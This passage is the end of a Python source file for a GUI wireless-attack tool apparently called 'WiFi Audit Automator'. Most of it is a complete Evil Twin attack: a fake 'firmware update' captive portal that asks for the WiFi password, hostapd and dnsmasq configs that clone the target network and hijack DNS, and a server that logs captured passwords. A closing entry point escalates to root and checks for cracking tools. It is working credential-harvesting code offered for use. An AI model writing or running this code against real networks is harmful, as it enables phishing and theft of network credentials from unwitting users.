        else:
            self.log_signal.emit("[WPS] WPS PIN not cracked in allotted time", "FAIL")

        self.progress_signal.emit(100)

    def _evil_twin_attack(self):
        """Deploy an Evil Twin AP with captive portal for credential harvesting."""
        self.log_signal.emit(f"[EVIL TWIN] Deploying Evil Twin for {self.ap.ssid}...", "ATTACK")
        self.status_signal.emit(f"Evil Twin: {self.ap.ssid}...")

        # Create portal directory
        portal_dir = os.path.join(self.temp_dir, "portal")
        os.makedirs(portal_dir, exist_ok=True)

        # Create a simple captive portal page
        portal_html = f"""<!DOCTYPE html>
        <html>
        <head><title>Network Update</title>
        <style>
        body {{ font-family: Arial; text-align: center; padding: 50px; background: #f5f5f5; }}
        .card {{ background: white; padding: 30px; border-radius: 10px; max-width: 400px; margin: auto; box-shadow: 0 4px 12px rgba(0,0,0,0.15); }}
        input {{ width: 100%; padding: 12px; margin: 8px 0; border: 1px solid #ddd; border-radius: 6px; font-size: 16px; }}
        button {{ background: #1a73e8; color: white; padding: 12px 30px; border: none; border-radius: 6px; font-size: 16px; cursor: pointer; }}
        h2 {{ color: #333; }}
        </style></head>
        <body>
        <div class="card">
            <h2>📶 Firmware Update Required</h2>
            <p>Your router requires a security firmware update.<br>Enter your WiFi password to proceed.</p>
            <form method="POST" action="/login">
                <input type="password" name="password" placeholder="WiFi Password" required>
                <br><br>
                <button type="submit">Update & Connect</button>
            </form>
        </div>
        </body></html>"""
        with open(os.path.join(portal_dir, "index.html"), 'w') as f:
            f.write(portal_html)

        self.progress_signal.emit(20)

        # Set up hostapd config
        hostapd_conf = f"""interface={self.mon_interface}
        driver=nl80211
        ssid={self.ap.ssid}
        hw_mode=g
        channel={self.ap.channel}
        auth_algs=1
        wpa=2
        wpa_passphrase=EvilTwinTemp123
        wpa_key_mgmt=WPA-PSK
        rsn_pairwise=CCMP
        """
        hostapd_file = os.path.join(self.temp_dir, "hostapd.conf")
        with open(hostapd_file, 'w') as f:
            f.write(hostapd_conf)

        # Set up dnsmasq config
        dnsmasq_conf = f"""interface={self.mon_interface}
        dhcp-range=192.168.1.2,192.168.1.100,255.255.255.0,24h
        dhcp-option=3,192.168.1.1
        dhcp-option=6,192.168.1.1
        address=/#/192.168.1.1
        """
        dnsmasq_file = os.path.join(self.temp_dir, "dnsmasq.conf")
        with open(dnsmasq_file, 'w') as f:
            f.write(dnsmasq_conf)

        self.progress_signal.emit(40)
        self.log_signal.emit(f"[EVIL TWIN] Starting Evil Twin AP: {self.ap.ssid}...", "ATTACK")

        # Start hostapd
        hostapd_proc = subprocess.Popen(
            ["hostapd", hostapd_file],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
        self.sleep(3)

        # Start dnsmasq
        dnsmasq_proc = subprocess.Popen(
            ["dnsmasq", "-C", dnsmasq_file, "-d"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
        self.sleep(2)

        self.progress_signal.emit(60)

        # Start a simple HTTP server for the captive portal
        import http.server
        import socketserver
        import threading

        class PortalHandler(http.server.SimpleHTTPRequestHandler):
            def __init__(self, *args, **kwargs):
                super().__init__(*args, directory=portal_dir, **kwargs)

            def do_POST(self):
                content_length = int(self.headers['Content-Length'])
                body = self.rfile.read(content_length).decode()
                password = ""
                if "password=" in body:
                    password = body.split("password=")[1].split("&")[0]
                
                # Log the captured password
                with open(os.path.join(portal_dir, "captured.txt"), 'a') as f:
                    f.write(f"{password}\n")

                self.send_response(200)
                self.send_header('Content-type', 'text/html')
                self.end_headers()
                self.wfile.write(b"<html><body><h2>Update Complete</h2><p>You may now close this page.</p></body></html>")

        # Start HTTP server in thread
        httpd = socketserver.TCPServer(("0.0.0.0", 80), PortalHandler)
        server_thread = threading.Thread(target=httpd.serve_forever, daemon=True)
        server_thread.start()

        self.progress_signal.emit(80)
        self.log_signal.emit(f"[EVIL TWIN] Captive portal running on 192.168.1.1:80", "ATTACK")
        self.log_signal.emit(f"[EVIL TWIN] Waiting for victims to connect...", "INFO")

        # Monitor for captured passwords
        start = time.time()
        timeout = 600  # 10 min
        captured = False

        while time.time() - start < timeout:
            if self._stop_flag:
                break

            cap_file = os.path.join(portal_dir, "captured.txt")
            if os.path.exists(cap_file) and os.path.getsize(cap_file) > 0:
                with open(cap_file) as f:
                    pwd = f.read().strip()
                    if pwd:
                        self.password_found.emit(self.ap.ssid, pwd)
                        captured = True
                        break

            self.sleep(5)
            elapsed = int(time.time() - start)
            self.progress_signal.emit(min(95, 80 + elapsed // 30))

        # Cleanup
        httpd.shutdown()
        hostapd_proc.terminate()
        dnsmasq_proc.terminate()
        hostapd_proc.wait()
        dnsmasq_proc.wait()

        if not captured:
            self.log_signal.emit("[EVIL TWIN] No credentials captured (no victims connected)", "FAIL")
        else:
            self.log_signal.emit("[EVIL TWIN] Evil Twin attack complete", "SUCCESS")

        self.progress_signal.emit(100)


# ═══════════════════════════════════════════════════════════════════════════
# ENTRY POINT
# ═══════════════════════════════════════════════════════════════════════════

def main():
    import sys

    if not hasattr(os, "geteuid"):
        print("This tool requires Linux/Kali Linux with wireless monitor-mode support.")
        sys.exit(1)

    # Check for root
    if os.geteuid() != 0:
        print("=" * 60)
        print("  WiFi Audit Automator v2.0")
        print("  Requires root privileges for monitor mode & packet injection")
        print("=" * 60)
        print("\n[*] Re-executing with sudo...\n")
        os.execvp("sudo", ["sudo", sys.executable] + sys.argv)

    if not ensure_dependencies():
        print("[!] Could not install all dependencies automatically.")
        print("[!] Please install the missing packages manually and run again.")
        sys.exit(1)

    if not HAVE_PYQT5 or not HAVE_CHARTS or not HAVE_REPORTLAB:
        if os.environ.get("WIFI_AUDIT_DEPS_ATTEMPTED") == "1":
            print("[!] Dependencies were installed, but Python imports are still failing.")
            print("[!] Close this terminal, open a new one, and run the script again.")
            sys.exit(1)
        print("[*] Dependencies installed. Restarting application...")
        os.environ["WIFI_AUDIT_DEPS_ATTEMPTED"] = "1"
        os.execv(sys.executable, [sys.executable] + sys.argv)

    # Verify tools
    required_tools = {
        "aircrack-ng": "aircrack-ng",
        "airmon-ng": "aircrack-ng",
        "airodump-ng": "aircrack-ng",
        "aireplay-ng": "aircrack-ng",
        "hcxdumptool": "hcxtools",
        "hcxpcapngtool": "hcxtools",
        "hashcat": "hashcat",
        "bully": "bully",
        "hostapd": "hostapd",
        "dnsmasq": "dnsmasq",
        "iwconfig": "wireless-tools",
    }

    missing = []
    for tool, pkg in required_tools.items():
        if subprocess.run(["which", tool], capture_output=True).returncode != 0:
            missing.append(f"  {tool:20s} → apt install {pkg}")

    if missing:
        print("=" * 60)
        print("  Missing Required Tools")
        print("=" * 60)
        for m in missing:
            print(m)
        print("\nInstall with:")
        print("  sudo apt update && sudo apt install -y aircrack-ng hcxtools hashcat bully hostapd dnsmasq wireless-tools")
        sys.exit(1)

    # Launch app
    app = QApplication(sys.argv)
    app.setApplicationName("WiFi Audit Automator v2.0")
    app.setOrganizationName("HackerAI")
    
    # Set app icon if available
    app.setWindowIcon(QIcon())

    window = WiFiAuditGUI()
    window.show()

    sys.exit(app.exec_())


if __name__ == "__main__":
    main()

